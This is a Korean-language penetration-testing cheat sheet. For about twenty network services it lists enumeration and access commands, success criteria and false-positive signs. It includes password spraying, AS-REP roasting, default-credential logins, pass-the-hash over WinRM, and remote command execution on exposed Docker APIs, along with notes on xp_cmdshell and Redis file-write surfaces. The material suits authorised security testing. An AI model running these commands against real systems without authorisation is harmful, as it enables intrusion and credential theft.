# 서비스별 명령과 판단 기준

> 자주 쓰는 명령만 나열한다; 버전 차이는 먼저 `--help`로 확인한다. 모든 명령에서 `<host>`, `<user>`, `<pass>`를 치환한다.

## FTP（21）

```bash
ftp -n <host> <<'EOF'
user anonymous anonymous@example.com
ls -la
bye
EOF
# 또는
curl -sS --max-time 5 ftp://anonymous:anonymous@<host>/
nmap -Pn -p21 --script ftp-anon,ftp-syst <host>
```

판단 기준: 익명으로 디렉터리 목록/다운로드 성공; banner에서 `vsftpd 2.3.4` 등 버전 단서 확인.
오탐 포인트: 220 banner만 있고 로그인 530; 익명 로그인 가능하나 디렉터리 비어 있음.

## SSH（22）

```bash
ssh -vvv -o BatchMode=yes <user>@<host> 2>&1 | grep -i 'authentications that can continue'
nxc ssh <host> -u users.txt -p passwords.txt --continue-on-success
```

판단 기준: 암호/키 로그인 성공; `auth methods`에 `publickey`만 있으면 먼저 키를 찾는다.
오탐 포인트: banner 버전 ≠ 악용 가능; fail2ban은 IP를 차단한다.

## SMTP（25/465/587）

```bash
nc <host> 25
VRFY root
EXPN postmaster
MAIL FROM:<a@example.com>
RCPT TO:<b@example.com>
```

판단 기준: VRFY/EXPN이 사용자를 반환; RCPT는 존재/존재하지 않는 사용자에 대해 응답이 다름; 오픈 릴레이(`nmap --script smtp-open-relay`).
오탐 포인트: 25는 닫혀 있지만 587은 열려 있음; 모두 250은 통일 응답.

## DNS（53）

```bash
dig @<host> AXFR example.com
dig @<host> version.bind CH TXT
dnsrecon -d example.com -n <host>
```

판단 기준: AXFR이 전체 존을 반환; 오픈 재귀; 버전 노출.
오탐 포인트: AXFR이 ACL에 의해 거부됨; 재귀만 하고 전송하지 않음.

## SMB（139/445）

```bash
nxc smb <host> -u '' -p '' --shares
nxc smb <host> -u guest -p '' --shares
nxc smb <host> -u <user> -p <pass> --users --groups --shares --pass-pol
smbclient -L //<host>/ -N
smbclient //<host>/<share> -N -c 'recurse ON; ls'
```

판정 기준: 널 세션/guest로 공유를 나열함; 읽을 수 있는 공유에 구성/백업/스크립트가 있음; `--pass-pol`로 잠금 정책을 읽음.
오탐 지점: 공유를 나열할 수 있지만 0바이트를 읽음; SMB1 꺼짐; 서명 강제.

## LDAP（389/636）

```bash
ldapsearch -x -H ldap://<host> -s base namingContexts
ldapsearch -x -H ldap://<host> -b "dc=example,dc=com" "(objectClass=user)" sAMAccountName
nxc ldap <host> -u '' -p '' --users
```

판정 기준: 익명으로 namingContexts/사용자를 읽음; 자격 증명으로 전체 사용자/그룹/설명 필드를 읽음.
오탐 지점: 익명은 RootDSE만 읽을 수 있음; 636은 인증서가 필요함.

## Kerberos（88）

```bash
nxc kerberos <host> -u users.txt -p ''
impacket-GetNPUsers example.com/ -usersfile users.txt -no-pass -dc-ip <host>
```

판정 기준: 사전 인증 없는 계정이 AS-REP를 반환함; 사용자 열거 응답 차이.
오탐 지점: 시계 오차 >5분이면 실패; 계정 없음과 비활성화 응답이 같을 수 있음.

## MSSQL（1433）

```bash
nxc mssql <host> -u sa -p '' 
nxc mssql <host> -u sa -p <pass> -q 'SELECT @@version'
impacket-mssqlclient <user>:<pass>@<host> -windows-auth
```

판정 기준: 로그인 성공; `SELECT IS_SRVROLEMEMBER('sysadmin')`가 1; `xp_cmdshell` 사용 가능.
오탐 지점: 로그인은 성공하지만 `xp_cmdshell`이 없음; 현재 데이터베이스만 읽을 수 있음.

## MySQL（3306）

```bash
mysql -h <host> -u root -p'' -e 'SELECT VERSION(); SHOW DATABASES;'
nxc mysql <host> -u root -p ''
```

판정 기준: root 빈/약한 비밀번호; `SHOW DATABASES` 다중 데이터베이스; `FILE` 권한으로 파일 읽기/쓰기 가능.
오탐 지점: `root`는 localhost만 허용; `FILE`이 회수됨.

## PostgreSQL（5432）

```bash
psql "host=<host> user=postgres password=<pass> dbname=postgres" -c 'SELECT version();'
nxc postgresql <host> -u postgres -p postgres
```

판정 기준: 약한 비밀번호/trust; `pg_read_file`/`COPY ... PROGRAM` 사용 가능.
오탐 지점: `pg_hba.conf`가 내부망만 허용; 슈퍼 사용자가 제한됨.

## Redis（6379）

```bash
redis-cli -h <host> INFO
redis-cli -h <host> CONFIG GET dir
redis-cli -h <host> CONFIG GET dbfilename
redis-cli -h <host> KEYS '*'
redis-cli -h <host> GET <key>
```

판정 기준: 인증 없이 `INFO` 반환; key 읽기/쓰기 가능; `CONFIG SET dir` 쓰기 가능(RDB 파일 쓰기 표면).
오탐: `NOAUTH`/`DENIED`; 읽기 전용 복제본; protected-mode가 원격 거부.

## MongoDB（27017）

```bash
mongosh "mongodb://<host>:27017" --quiet --eval 'db.adminCommand({listDatabases:1})'
mongosh "mongodb://<host>:27017/<db>" --quiet --eval 'db.getCollectionNames()'
```

판정 기준: 인증 없이 데이터베이스/컬렉션/문서 나열; 자격 증명으로 업무 DB 읽기.
오탐: `unauthorized`; `admin`의 버전 정보만 읽을 수 있음.

## Elasticsearch（9200）

```bash
curl -sS http://<host>:9200/
curl -sS http://<host>:9200/_cat/indices?v
curl -sS 'http://<host>:9200/<index>/_search?size=1'
```

판정 기준: 인증 없이 클러스터 정보/인덱스/문서 반환; 자격 증명으로 업무 인덱스 읽기.
오탐: 401/403; `_cluster/health`만 열려 있음.

## Docker API（2375/2376）

```bash
curl -sS http://<host>:2375/version
curl -sS http://<host>:2375/containers/json
curl -sS http://<host>:2375/images/json
docker -H tcp://<host>:2375 ps
docker -H tcp://<host>:2375 exec <id> id
```

판정 기준: 컨테이너/이미지 나열; `exec` 성공; 호스트 디렉터리 마운트.
오탐: `/version`만 열려 있음; 2376은 클라이언트 인증서 필요; socket 프록시가 경로 제한.

## Kubernetes（6443/10250/2379）

```bash
curl -sk https://<host>:6443/version
curl -sk https://<host>:6443/api/v1/namespaces
curl -sk https://<host>:10250/pods
curl -sk https://<host>:10250/metrics
curl -sS http://<host>:2379/v2/keys
kubectl --server=https://<host>:6443 --token=<t> auth can-i --list
```

판정 기준: namespace/pod/secret 나열; Kubelet 익명 `/pods`; etcd keys 읽기.
오탐: 401/403; Kubelet은 `/metrics`만 열려 있음; etcd는 `/health`만 열려 있음.

## IPMI（623/UDP）

```bash
ipmitool -I lanplus -H <host> -U ADMIN -P ADMIN chassis status
ipmitool -I lanplus -H <host> -U ADMIN -P ADMIN user list
nmap -sU -p623 --script ipmi-cipher-zero <host>
```

판정 기준: 기본 자격 증명 로그인; 사용자/전원 상태 읽기; SOL 사용 가능.
오탐: RMCP+ 인증 실패; cipher 0에만 응답.

## SNMP（161/UDP）

```bash
snmpwalk -v2c -c public <host>
snmpwalk -v2c -c private <host> 1.3.6.1.2.1.25.4.2.1.2
snmp-check <host> -c public
```

판정 기준: public/private 읽기 시스템/프로세스/인터페이스/소프트웨어; 쓰기 가능 OID.
함정 포인트: 타임아웃; sysDescr만 반환.

## RDP（3389）

```bash
nxc rdp <host> -u <user> -p <pass>
xfreerdp /v:<host> /u:<user> /p:<pass> /cert:ignore
nmap -p3389 --script rdp-enum-encryption <host>
```

판정 기준: 로그인 성공; NLA 비활성화; 인증서 정보로 호스트 이름/도메인 유출.
함정 포인트: NLA 강제; 계정 잠금.

## WinRM（5985/5986）

```bash
nxc winrm <host> -u <user> -p <pass> -x whoami
nxc winrm <host> -u <user> -H <ntlm> -x hostname
evil-winrm -i <host> -u <user> -p <pass>
```

판정 기준: 명령 실행 성공; `whoami /priv`에서 높은 권한 확인.
함정 포인트: 5985 닫힘; Kerberos만 허용; HTTP가 프록시에 의해 차단됨.
